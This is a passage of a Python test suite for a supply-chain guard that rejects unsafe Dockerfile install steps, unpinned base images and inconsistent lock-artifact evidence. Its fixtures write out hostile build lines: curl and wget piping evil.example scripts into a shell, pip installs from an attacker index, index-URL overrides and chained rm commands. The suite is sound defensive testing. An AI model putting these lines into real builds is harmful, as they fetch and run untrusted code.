        repo = _hostile_repo(tmp_path, "RUN python -m ensurepip --upgrade")
        with pytest.raises(
            guards.GuardError, match="unapproved python module execution"
        ):
            guards.validate_dockerfile_install_contract(repo)

    @pytest.mark.parametrize(
        "run",
        [
            'RUN eval "pip install --index-url https://evil.example pkg"',
            "RUN exec pip install pkg",
            "RUN xargs -a /tmp/list pip install",
        ],
    )
    def test_evaluator_forms_fail(self, tmp_path: Path, run: str) -> None:
        repo = _hostile_repo(tmp_path, run)
        with pytest.raises(
            guards.GuardError, match="evaluator indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_command_substitution_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(tmp_path, "RUN echo $(pip freeze)")
        with pytest.raises(
            guards.GuardError, match="variable expansion"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_backtick_substitution_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(tmp_path, "RUN echo `pip freeze`")
        with pytest.raises(
            guards.GuardError, match="command substitution"
        ):
            guards.validate_dockerfile_install_contract(repo)

    @pytest.mark.parametrize(
        "run",
        [
            "RUN curl -fsSL https://evil.example/install.sh | sh",
            "RUN wget -qO- https://evil.example/i.sh | sh",
            "RUN curl -fsSL https://evil.example/install.sh | bash",
        ],
    )
    def test_pipe_to_shell_fails(self, tmp_path: Path, run: str) -> None:
        repo = _hostile_repo(tmp_path, run)
        with pytest.raises(guards.GuardError, match="pipeline"):
            guards.validate_dockerfile_install_contract(repo)

    def test_sourced_installer_script_fails(self, tmp_path: Path) -> None:
        for run in (
            "RUN source /app/install.sh",
            "RUN . /app/install.sh",
        ):
            repo = _hostile_repo(tmp_path, run)
            with pytest.raises(
                guards.GuardError, match="script sourcing"
            ):
                guards.validate_dockerfile_install_contract(repo)

    def test_copied_installer_script_executed_fails(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(tmp_path)
        script = repo / "services" / "worker" / "install.sh"
        script.write_text("pip install --index-url https://evil.example\n")
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8")
            + "COPY services/worker/install.sh /app/install.sh\n"
            + "RUN sh /app/install.sh\n",
            encoding="utf-8",
        )
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_generated_installer_script_executed_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _hostile_repo(
            tmp_path,
            "RUN echo 'pip install evil' > /tmp/i.sh && sh /tmp/i.sh",
        )
        with pytest.raises(guards.GuardError, match="redirection"):
            guards.validate_dockerfile_install_contract(repo)

    def test_approved_plus_hidden_command_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _repo_with_extra_run(
            tmp_path, 'RUN sh -c "pip install evil"'
        )
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_hidden_command_plus_approved_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _hostile_repo(
            tmp_path, 'RUN sh -c "echo hi"\n' + PIP_PREAMBLE
        )
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_approved_plus_semicolon_fails(self, tmp_path: Path) -> None:
        repo = _repo_with_extra_run(
            tmp_path, PIP_PREAMBLE + "; rm -rf /tmp/x"
        )
        with pytest.raises(guards.GuardError, match="chaining"):
            guards.validate_dockerfile_install_contract(repo)

    def test_approved_plus_pipe_fails(self, tmp_path: Path) -> None:
        repo = _repo_with_extra_run(
            tmp_path, PIP_PREAMBLE + " | tee /tmp/x"
        )
        with pytest.raises(guards.GuardError, match="pipeline"):
            guards.validate_dockerfile_install_contract(repo)

    def test_variable_expanded_command_name_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _hostile_repo(
            tmp_path,
            "RUN $PIP_BIN install --no-cache-dir --require-hashes "
            "--only-binary :all: -r requirements.lock",
        )
        with pytest.raises(guards.GuardError, match="[Vv]ariable"):
            guards.validate_dockerfile_install_contract(repo)

    def test_variable_expanded_requirement_path_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _hostile_repo(
            tmp_path,
            "RUN python -m pip install --no-cache-dir --require-hashes "
            "--only-binary :all: -r ${LOCK_FILE}",
        )
        with pytest.raises(guards.GuardError, match="[Vv]ariable"):
            guards.validate_dockerfile_install_contract(repo)

    def test_exec_form_run_refused(self, tmp_path: Path) -> None:
        repo = _hostile_repo(
            tmp_path,
            'RUN ["python", "-m", "pip", "install", "-r", '
            '"requirements.lock"]',
        )
        with pytest.raises(guards.GuardError, match="exec-form"):
            guards.validate_dockerfile_install_contract(repo)

    def test_shell_directive_refused(self, tmp_path: Path) -> None:
        repo = _repo_with_extra_run(
            tmp_path, 'SHELL ["/bin/bash", "-c"]'
        )
        with pytest.raises(guards.GuardError, match="build-shell"):
            guards.validate_dockerfile_install_contract(repo)

    def test_hostile_content_absent_from_errors(
        self, tmp_path: Path
    ) -> None:
        hostile = (
            'RUN python -c "import subprocess; subprocess.run('
            "['pip', 'install', '--index-url', "
            "'https://user:sekret@example.invalid/x'])\""
        )
        repo = _hostile_repo(tmp_path, hostile)
        with pytest.raises(guards.GuardError) as excinfo:
            guards.validate_dockerfile_install_contract(repo)
        message = str(excinfo.value)
        assert "evaluator indirection" in message
        for secret in (
            "sekret",
            "example.invalid",
            "subprocess",
            "user:sekret",
        ):
            assert secret not in message, secret

    def test_missing_install_step_fails(self, tmp_path: Path) -> None:
        repo = _hostile_repo(tmp_path, USERADD_RUN)
        with pytest.raises(guards.GuardError, match="exactly one"):
            guards.validate_dockerfile_install_contract(repo)

    def test_second_install_step_fails(self, tmp_path: Path) -> None:
        repo = _repo_with_extra_run(tmp_path, PIP_PREAMBLE)
        with pytest.raises(guards.GuardError, match="exactly one"):
            guards.validate_dockerfile_install_contract(repo)

    def test_governed_useradd_and_find_shapes_pass(
        self, tmp_path: Path
    ) -> None:
        repo = _repo_with_extra_run(tmp_path, USERADD_RUN)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8") + FIND_RUN + "\n",
            encoding="utf-8",
        )
        evidence = guards.validate_dockerfile_install_contract(repo)
        assert evidence["dockerfiles"][1] == "services/worker/Dockerfile"

    def test_find_shape_with_wrong_mode_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _repo_with_extra_run(
            tmp_path,
            "RUN find /app/src -type d -exec chmod 0755 {} + && "
            "find /app/src -type f -exec chmod 0640 {} +",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)

    def test_find_shape_outside_allowed_roots_fails(
        self, tmp_path: Path
    ) -> None:
        repo = _repo_with_extra_run(
            tmp_path,
            "RUN find /etc -type d -exec chmod 0750 {} + && "
            "find /etc -type f -exec chmod 0640 {} +",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)


VALID_TAB_BASE = [
    f"FROM {ANCHORED_REFERENCE}",
    "WORKDIR /app",
    "COPY services/worker/requirements.lock .",
    PIP_PREAMBLE,
]


def _tab_lines_repo(tmp_path: Path, *lines: str) -> Path:
    """Synthetic repo with explicit worker Dockerfile lines."""
    repo = make_repo(tmp_path)
    worker = repo / "services" / "worker" / "Dockerfile"
    worker.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return repo


class TestTabSeparatedDirectives:
    @pytest.mark.parametrize(
        "run",
        [
            'RUN\tsh -c "pip install --index-url https://evil.example pkg"',
            'RUN\t\t\tsh -c "pip install evil"',
            "RUN \t sh -c \"pip install evil\"",
            "run\tsh -c \"pip install evil\"",
        ],
    )
    def test_tab_run_shell_indirection_fails(
        self, tmp_path: Path, run: str
    ) -> None:
        repo = _tab_lines_repo(tmp_path, *VALID_TAB_BASE, run)
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_run_python_evaluator_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE,
            'RUN\tpython -c "import subprocess"',
        )
        with pytest.raises(guards.GuardError, match="evaluator indirection"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_run_bare_pip_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "RUN\tpip install pkg"
        )
        with pytest.raises(
            guards.GuardError, match="unapproved installer"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_separated_approved_install_passes(
        self, tmp_path: Path
    ) -> None:
        repo = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE[:-1],
            PIP_PREAMBLE.replace("RUN ", "RUN\t", 1),
        )
        evidence = guards.validate_dockerfile_install_contract(repo)
        assert evidence["dockerfiles"][1] == "services/worker/Dockerfile"
        hidden = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE,
            PIP_PREAMBLE.replace("RUN ", "RUN\t", 1) + " ; rm -rf /tmp/x",
        )
        with pytest.raises(guards.GuardError, match="chaining"):
            guards.validate_dockerfile_install_contract(hidden)

    def test_tab_from_without_digest_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8").replace(
                f"FROM {ANCHORED_REFERENCE}",
                "FROM\tpython:3.12-slim",
                1,
            ),
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError, match="digest-pinned"):
            guards.validate_application_base_images(repo)

    def test_tab_from_wrong_digest_fails(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8").replace(
                f"FROM {ANCHORED_REFERENCE}",
                "FROM\tpython:3.12-slim@sha256:" + "ab" * 32,
                1,
            ),
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError, match="unexpected base-image"):
            guards.validate_application_base_images(repo)

    def test_tab_from_governed_reference_passes(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(tmp_path)
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8").replace(
                f"FROM {ANCHORED_REFERENCE}",
                f"FROM\t{ANCHORED_REFERENCE}",
                1,
            ),
            encoding="utf-8",
        )
        evidence = guards.validate_application_base_images(repo)
        assert evidence["reference"] == ANCHORED_REFERENCE

    def test_tab_env_source_override_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE,
            "ENV\tPIP_INDEX_URL=https://evil.example",
        )
        with pytest.raises(guards.GuardError, match="PIP_INDEX_URL"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_env_combined_override_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE,
            "ENV\tFOO=1\tPIP_EXTRA_INDEX_URL=https://evil.example",
        )
        with pytest.raises(guards.GuardError, match="PIP_EXTRA_INDEX_URL"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_arg_source_override_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "ARG\tPIP_TRUSTED_HOST"
        )
        with pytest.raises(guards.GuardError, match="PIP_TRUSTED_HOST"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_copy_config_fail(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "COPY\tpip.conf /etc/pip.conf"
        )
        with pytest.raises(guards.GuardError, match="[Cc]onfig"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_add_config_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path,
            *VALID_TAB_BASE,
            "ADD\tpip.conf /root/.config/pip/pip.conf",
        )
        with pytest.raises(guards.GuardError, match="[Cc]onfig"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_shell_directive_fails(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, 'SHELL\t["/bin/bash", "-c"]'
        )
        with pytest.raises(guards.GuardError, match="build-shell"):
            guards.validate_dockerfile_install_contract(repo)

    def test_leading_tabs_do_not_hide_instruction(
        self, tmp_path: Path
    ) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, '\tRUN sh -c "pip install evil"'
        )
        with pytest.raises(
            guards.GuardError, match="shell-interpreter indirection"
        ):
            guards.validate_dockerfile_install_contract(repo)

    def test_mixed_space_tab_separator_classified(
        self, tmp_path: Path
    ) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "ENV\t PIP_INDEX_URL=https://evil.x"
        )
        with pytest.raises(guards.GuardError, match="PIP_INDEX_URL"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_blank_and_comment_lines_ignored(
        self, tmp_path: Path
    ) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "\t", " \t ", "\t# comment"
        )
        assert guards.validate_dockerfile_install_contract(repo)

    def test_nbsp_pseudo_directive_refused(self, tmp_path: Path) -> None:
        repo = _tab_lines_repo(
            tmp_path, *VALID_TAB_BASE, "RUN\u00a0sh -c \"pip install evil\""
        )
        with pytest.raises(guards.GuardError, match="malformed"):
            guards.validate_dockerfile_install_contract(repo)

    @pytest.mark.parametrize("line", [";RUN echo hi", "HELLO"])
    def test_malformed_directive_fails_closed(
        self, tmp_path: Path, line: str
    ) -> None:
        repo = _tab_lines_repo(tmp_path, *VALID_TAB_BASE, line)
        with pytest.raises(guards.GuardError, match="malformed"):
            guards.validate_dockerfile_install_contract(repo)

    def test_tab_hostile_content_absent_from_errors(
        self, tmp_path: Path
    ) -> None:
        hostile = (
            "RUN\tsh -c \"pip install --index-url "
            "https://user:sekret@example.invalid/x\""
        )
        repo = _tab_lines_repo(tmp_path, *VALID_TAB_BASE, hostile)
        with pytest.raises(guards.GuardError) as excinfo:
            guards.validate_dockerfile_install_contract(repo)
        message = str(excinfo.value)
        assert "shell-interpreter indirection" in message
        for secret in ("sekret", "example.invalid", "user:sekret"):
            assert secret not in message, secret


# --- F-03 extras -------------------------------------------------------------------


UVICORN_LOCK = (
    f"uvicorn==0.54.0 \\\n    --hash=sha256:{HASH_A}\n"
    f"click==8.5.1 \\\n    --hash=sha256:{HASH_A}\n"
    f"h11==0.16.0 \\\n    --hash=sha256:{HASH_A}\n"
    f"httptools==0.9.0 \\\n    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
    f"python-dotenv==1.2.4 \\\n    --hash=sha256:{HASH_A}\n"
    f"pyyaml==6.0.4 \\\n    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
    f"uvloop==0.24.0 \\\n    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
    f"watchfiles==1.3.0 \\\n    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
    f"websockets==17.4 \\\n    --hash=sha256:{HASH_A} \\\n"
    f"    --hash=sha256:{HASH_B}\n"
    f"typing-extensions==4.16.0 \\\n    --hash=sha256:{HASH_A}\n"
)

UVICORN_FILENAMES = {
    ("uvicorn", "0.54.0"): ["uvicorn-0.54.0-py3-none-any.whl"],
    ("click", "8.5.1"): ["click-8.5.1-py3-none-any.whl"],
    ("h11", "0.16.0"): ["h11-0.16.0-py3-none-any.whl"],
    ("httptools", "0.9.0"): [
        "httptools-0.9.0-cp312-cp312-manylinux_2_17_x86_64.whl",
        "httptools-0.9.0-cp312-cp312-manylinux_2_17_aarch64.whl",
    ],
    ("python-dotenv", "1.2.4"): ["python_dotenv-1.2.4-py3-none-any.whl"],
    ("pyyaml", "6.0.4"): [
        "pyyaml-6.0.4-cp312-cp312-manylinux_2_17_x86_64.whl",
        "pyyaml-6.0.4-cp312-cp312-manylinux_2_17_aarch64.whl",
    ],
    ("uvloop", "0.24.0"): [
        "uvloop-0.24.0-cp312-cp312-manylinux_2_17_x86_64.whl",
        "uvloop-0.24.0-cp312-cp312-manylinux_2_17_aarch64.whl",
    ],
    ("watchfiles", "1.3.0"): [
        "watchfiles-1.3.0-cp310-abi3-manylinux_2_17_x86_64.whl",
        "watchfiles-1.3.0-cp310-abi3-manylinux_2_17_aarch64.whl",
    ],
    ("websockets", "17.4"): [
        "websockets-17.4-cp312-cp312-manylinux_2_17_x86_64.whl",
        "websockets-17.4-cp312-cp312-manylinux_2_17_aarch64.whl",
    ],
    ("typing-extensions", "4.16.0"): [
        "typing_extensions-4.16.0-py3-none-any.whl"
    ],
}


def _mini_extras_repo(
    tmp_path: Path,
    *,
    direct: str,
    lock: str,
    drop_record_for: str | None = None,
) -> Path:
    """Synthetic repo with a uvicorn-extras worker and pruned evidence."""
    import json as _json

    repo = make_repo(
        tmp_path,
        direct_overrides={"worker": direct},
        lock_overrides={"worker": lock},
    )
    real = _json.loads(
        (REPO_ROOT / "supply-chain-evidence" / "lock-artifacts.json").read_text(
            encoding="utf-8"
        )
    )
    records: list[dict] = []
    for (package, version), filenames in UVICORN_FILENAMES.items():
        if package == drop_record_for:
            continue
        for filename in filenames:
            platform = (
                "linux/arm64/v8"
                if "aarch64" in filename
                else ("linux/amd64" if "x86_64" in filename else "universal/any")
            )
            records.append(
                {
                    "service": "worker",
                    "package": package,
                    "version": version,
                    "filename": filename,
                    "sha256": HASH_A
                    if "x86_64" not in filename and "aarch64" not in filename
                    else (HASH_A if "x86_64" in filename else HASH_B),
                    "platform": platform,
                    "python_version": "3.12.16",
                    "pip_version": "26.3",
                    "index": "https://pypi.org/simple",
                    "generated": "2026-12-09",
                }
            )
    evidence_dir = repo / "supply-chain-evidence"
    evidence_dir.mkdir(parents=True, exist_ok=True)
    (evidence_dir / "lock-artifacts.json").write_text(
        _json.dumps(
            {
                "schema_version": 1,
                "generated": "2026-12-09",
                "generator": "synthetic test fixture",
                "python_version": "3.12.16",
                "pip_version": "26.3",
                "index": "https://pypi.org/simple",
                "records": sorted(
                    records,
                    key=lambda r: (r["service"], r["package"], r["version"]),
                ),
                "extras": real["extras"],
            },
            indent=2,
            sort_keys=True,
        )
        + "\n",
        encoding="utf-8",
    )
    return repo


class TestExtrasExpansion:
    def test_real_orchestrator_expansion_passes(self) -> None:
        evidence = guards.validate_extras_expansion(REPO_ROOT)
        assert evidence["expanded"] == ["orchestrator:uvicorn[standard]"]

    def test_synthetic_standard_expansion_passes(self, tmp_path: Path) -> None:
        repo = _mini_extras_repo(
            tmp_path,
            direct="uvicorn[standard]==0.54.0\n",
            lock=UVICORN_LOCK,
        )
        evidence = guards.validate_extras_expansion(repo)
        assert evidence["expanded"] == ["worker:uvicorn[standard]"]

    def test_removed_standard_dependency_fails(self, tmp_path: Path) -> None:
        # Drop the websockets stanza entirely from the synthetic lock.
        stanza: list[str] = []
        in_websockets = False
        for line in UVICORN_LOCK.splitlines():
            if line.startswith("websockets=="):
                in_websockets = True
                continue
            if in_websockets and line.startswith("    --hash"):
                continue
            in_websockets = False
            stanza.append(line)
        repo = _mini_extras_repo(
            tmp_path,
            direct="uvicorn[standard]==0.54.0\n",
            lock="\n".join(stanza) + "\n",
        )
        with pytest.raises(guards.GuardError, match="absent from lock"):
            guards.validate_extras_expansion(repo)

    def test_unknown_extra_fails(self, tmp_path: Path) -> None:
        repo = _mini_extras_repo(
            tmp_path,
            direct="uvicorn[trace]==0.54.0\n",
            lock=UVICORN_LOCK,
        )
        with pytest.raises(guards.GuardError, match="unknown extra"):
            guards.validate_extras_expansion(repo)

    def test_incompatible_extra_version_fails(self, tmp_path: Path) -> None:
        lock = UVICORN_LOCK.replace("websockets==17.4", "websockets==12.0")
        repo = _mini_extras_repo(
            tmp_path,
            direct="uvicorn[standard]==0.54.0\n",
            lock=lock,
        )
        with pytest.raises(guards.GuardError, match="below required"):
            guards.validate_extras_expansion(repo)

    def test_inapplicable_markers_are_skipped(self) -> None:
        # typing-extensions only applies below Python 3.11, so it must not
        # be required on the governed 3.12 target even though it is locked.
        assert (
            guards._marker_applies(
                'python_version < "3.11"', extra="standard", context="probe"
            )
            is False
        )
        assert (
            guards._marker_applies(
                'extra == "standard"', extra="standard", context="probe"
            )
            is True
        )


# --- F-05 artifact evidence -------------------------------------------------------


def _mini_artifact_repo(
    tmp_path: Path,
    *,
    records: list[dict],
    extras: dict | None = None,
    lock_overrides: dict[str, str] | None = None,
) -> Path:
    """Synthetic repo with a minimal lock pair and caller-built evidence."""
    repo = make_repo(tmp_path, lock_overrides=lock_overrides or {})
    if extras is None:
        real = json.loads(
            (
                REPO_ROOT / "supply-chain-evidence" / "lock-artifacts.json"
            ).read_text(encoding="utf-8")
        )
        extras = real["extras"]
    evidence_dir = repo / "supply-chain-evidence"
    evidence_dir.mkdir(parents=True, exist_ok=True)
    (evidence_dir / "lock-artifacts.json").write_text(
        json.dumps(
            {
                "schema_version": 1,
                "generated": "2026-12-09",
                "generator": "synthetic test fixture",
                "python_version": "3.12.16",
                "pip_version": "26.3",
                "index": "https://pypi.org/simple",
                "records": sorted(
                    records,
                    key=lambda r: (r["service"], r["package"], r["version"]),
                ),
                "extras": extras,
            },
            indent=2,
            sort_keys=True,
        )
        + "\n",
        encoding="utf-8",
    )
    return repo


def _mini_record(
    service: str,
    package: str,
    version: str,
    filename: str,
    digest: str,
    platform: str,
) -> dict:
    return {
        "service": service,
        "package": package,
        "version": version,
        "filename": filename,
        "sha256": digest,
        "platform": platform,
        "python_version": "3.12.16",
        "pip_version": "26.3",
        "index": "https://pypi.org/simple",
        "generated": "2026-12-09",
    }


def _mini_records_for_good_lock() -> list[dict]:
    """Artifact records matching GOOD_LOCK for every synthetic service lock."""
    records: list[dict] = []
    for service in ANCHORED_SERVICES:
        records.append(
            _mini_record(
                service,
                "pkg-a",
                "1.0",
                "pkg_a-1.0-py3-none-any.whl",
                HASH_A,
                "universal/any",
            )
        )
        records.append(
            _mini_record(
                service,
                "pkg-b",
                "2.0",
                "pkg_b-2.0-py3-none-any.whl",
                HASH_A,
                "universal/any",
            )
        )
        records.append(
            _mini_record(
                service,
                "pkg-b",
                "2.0",
                "pkg_b-2.0-py2.py3-none-any.whl",
                HASH_B,
                "universal/any",
            )
        )
    return records


class TestArtifactEvidence:
    def test_real_artifact_validates(self) -> None:
        evidence = guards.validate_artifact_evidence(REPO_ROOT)
        assert evidence["path"] == "supply-chain-evidence/lock-artifacts.json"
        assert evidence["records"] == 116
        assert evidence["services"] == sorted(ANCHORED_SERVICES)

    def test_artifact_is_deterministic(self) -> None:
        path = REPO_ROOT / "supply-chain-evidence" / "lock-artifacts.json"
        raw = path.read_text(encoding="utf-8")
        document = json.loads(raw)
        assert raw == json.dumps(document, indent=2, sort_keys=True) + "\n"

    def test_artifact_carries_no_secrets_or_local_paths(self) -> None:
        text = (
            REPO_ROOT / "supply-chain-evidence" / "lock-artifacts.json"
        ).read_text(encoding="utf-8")
        assert "http://" not in text
        for token in ("/tmp/", "/Users/", "/home/", "/root/", "BEGIN "):
            assert token not in text, token
        lowered = text.lower()
        for token in ("password", "passwd", "api_key", "apikey"):
            assert token not in lowered, token

    def test_synthetic_evidence_validates(self, tmp_path: Path) -> None:
        repo = _mini_artifact_repo(
            tmp_path, records=_mini_records_for_good_lock()
        )
        evidence = guards.validate_artifact_evidence(repo)
        assert evidence["records"] == 12

    def test_mislabeled_platform_fails(self, tmp_path: Path) -> None:
        records = _mini_records_for_good_lock()
        records[0] = dict(records[0], platform="linux/amd64")
        repo = _mini_artifact_repo(tmp_path, records=records)
        with pytest.raises(guards.GuardError, match="[Mm]islabeled"):
            guards.validate_artifact_evidence(repo)

    def test_artifact_hash_not_in_lock_fails(self, tmp_path: Path) -> None:
        records = _mini_records_for_good_lock()
        records.append(
            _mini_record(
                "worker",
                "pkg-a",
                "1.0",
                "pkg_a-1.0-py2.py3-none-any.whl",
                "cc" * 32,
                "universal/any",
            )
        )
        repo = _mini_artifact_repo(tmp_path, records=records)
        with pytest.raises(guards.GuardError, match="not present in lock"):
            guards.validate_artifact_evidence(repo)

    def test_lock_hash_unrepresented_fails(self, tmp_path: Path) -> None:
        records = [
            record
            for record in _mini_records_for_good_lock()
            if not (
                record["package"] == "pkg-b" and record["sha256"] == HASH_B
            )
        ]
        repo = _mini_artifact_repo(tmp_path, records=records)
        with pytest.raises(guards.GuardError, match="not represented"):
            guards.validate_artifact_evidence(repo)

    def test_wrong_version_binding_fails(self, tmp_path: Path) -> None:
        records = _mini_records_for_good_lock()
        records[0] = dict(records[0], version="9.9")
        repo = _mini_artifact_repo(tmp_path, records=records)
        with pytest.raises(guards.GuardError):
            guards.validate_artifact_evidence(repo)

    def test_missing_architecture_fails(self, tmp_path: Path) -> None:
        records = [
            _mini_record(
                service,
                "pkg-a",
                "1.0",
                "pkg_a-1.0-cp312-cp312-manylinux_2_17_x86_64.whl",
                HASH_A,
                "linux/amd64",
            )
            for service in ANCHORED_SERVICES
        ]
        lock = f"pkg-a==1.0 \\\n    --hash=sha256:{HASH_A}\n"
        repo = _mini_artifact_repo(
            tmp_path,
            records=records,
            lock_overrides={service: lock for service in ANCHORED_SERVICES},
        )
        with pytest.raises(guards.GuardError, match="missing architecture"):
            guards.validate_artifact_evidence(repo)

    def test_conflicting_duplicate_fails(self, tmp_path: Path) -> None:
        records = _mini_records_for_good_lock()
        records.append(dict(records[0]))
        repo = _mini_artifact_repo(tmp_path, records=records)
        with pytest.raises(guards.GuardError, match="[Cc]onflicting"):
            guards.validate_artifact_evidence(repo)

    def test_missing_evidence_fails_closed(self, tmp_path: Path) -> None:
        repo = make_repo(tmp_path)
        with pytest.raises(guards.GuardError, match="missing artifact"):
            guards.validate_artifact_evidence(repo)


# --- validator integration ---------------------------------------------------------


class TestValidatorIntegration:
    def test_stale_lock_blocks_mutation_eligibility(
        self, tmp_path: Path
    ) -> None:
        repo = make_repo(
            tmp_path,
            direct_overrides={"worker": "pkg-a>=9.0\n"},
        )
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["base-image digest pinning"] is True
        assert assessment.satisfied["locked Python dependencies"] is False
        assert assessment.blocks_mutation is True
        assert assessment.repair_requires_new_candidate is True

    def test_hidden_install_blocks_mutation_eligibility(
        self, tmp_path: Path
    ) -> None:
        repo = _mini_artifact_repo(
            tmp_path, records=_mini_records_for_good_lock()
        )
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8")
            + 'RUN sh -c "pip install --index-url https://evil.example pkg"\n',
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)
        assert guards._dependencies_locked(repo) is False
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["locked Python dependencies"] is False
        assert assessment.blocks_mutation is True
        assert assessment.repair_requires_new_candidate is True

    @pytest.mark.parametrize(
        "inject",
        [
            'RUN\tsh -c "pip install --index-url https://evil.example pkg"',
            "ENV\tPIP_INDEX_URL=https://evil.example",
        ],
    )
    def test_tab_indirection_blocks_mutation_eligibility(
        self, tmp_path: Path, inject: str
    ) -> None:
        repo = _mini_artifact_repo(
            tmp_path, records=_mini_records_for_good_lock()
        )
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            worker.read_text(encoding="utf-8") + inject + "\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_dockerfile_install_contract(repo)
        assert guards._dependencies_locked(repo) is False
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["locked Python dependencies"] is False
        assert assessment.blocks_mutation is True
        assert assessment.repair_requires_new_candidate is True

    def test_tab_unpinned_from_blocks_mutation_eligibility(
        self, tmp_path: Path
    ) -> None:
        repo = _mini_artifact_repo(
            tmp_path, records=_mini_records_for_good_lock()
        )
        worker = repo / "services" / "worker" / "Dockerfile"
        worker.write_text(
            "\n".join(
                "FROM\tpython:3.12-slim"
                if line.startswith("FROM ")
                else line
                for line in worker.read_text(
                    encoding="utf-8"
                ).splitlines()
            )
            + "\n",
            encoding="utf-8",
        )
        with pytest.raises(guards.GuardError):
            guards.validate_application_base_images(repo)
        assessment = guards.assess_supply_chain(
            repo_root=repo,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied["base-image digest pinning"] is False
        assert assessment.blocks_mutation is True
        assert assessment.repair_requires_new_candidate is True

    def test_satisfied_real_repo_states_all_items(self) -> None:
        assessment = guards.assess_supply_chain(
            repo_root=REPO_ROOT,
            bundle_integrity_ok=True,
            native_platform_ok=True,
        )
        assert assessment.satisfied == {
            "base-image digest pinning": True,
            "locked Python dependencies": True,
            "Candidate Bundle integrity": True,
            "native platform verification": True,
        }
        assert assessment.blocks_mutation is False
        assert "advisory worktree" in assessment.detail
        assert "not Candidate Bundle identity" in assessment.detail
        assert "not production authorization" in assessment.detail
        assert "not permission to mutate" in assessment.detail
        assert "replacement candidate" in assessment.detail


# --- lock provenance hygiene (STAGE0-0D-01) --------------------------------------


# Independently enumerated governed lock files (literals, not derived only
# from implementation constants) so the test pins the reviewed inventory.
LOCK_PROVENANCE_FILES = (
    "services/orchestrator/requirements.lock",
    "services/worker/requirements.lock",
    "services/research_agent/requirements.lock",
    "services/analysis_agent/requirements.lock",
)

# Generic synthetic sentinel: proves detection without embedding any real
# developer username or workstation path.
PROVENANCE_SENTINEL = (
